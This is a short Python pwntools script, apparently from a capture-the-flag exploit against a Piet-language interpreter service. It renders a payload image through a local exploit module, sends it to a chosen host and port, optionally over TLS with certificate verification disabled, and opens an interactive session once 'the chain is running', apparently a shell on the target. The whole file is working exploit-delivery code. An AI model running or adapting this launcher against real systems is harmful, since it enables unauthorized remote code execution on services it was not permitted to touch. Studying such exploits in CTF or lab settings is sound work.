#!/usr/bin/env python3
import argparse
import ssl
import sys
from pathlib import Path

from pwn import context, remote

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))

import exploit

context.log_level = "error"


def main():
    ap = argparse.ArgumentParser(description="run the piet exploit")
    ap.add_argument("host")
    ap.add_argument("port", type=int)
    ap.add_argument("--ssl", action="store_true", help="wrap in TLS, like ncat --ssl")
    args = ap.parse_args()

    payload = exploit.render(str(HERE / "pwn.png"))
    print("[*] payload: %d instructions, %d x %d, %d bytes"
          % (payload.insns, len(payload.grid[0]), len(payload.grid),
             len(payload.blob)))

    kw = {}
    if args.ssl:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        kw = {"ssl": True, "ssl_context": ctx, "sni": args.host}

    io = remote(args.host, args.port, **kw)
    io.send(payload.blob)
    io.recvuntil(b"halted\n", timeout=120)
    print("[*] interpret_program returned, the chain is running")

    io.interactive()


if __name__ == "__main__":
    main()
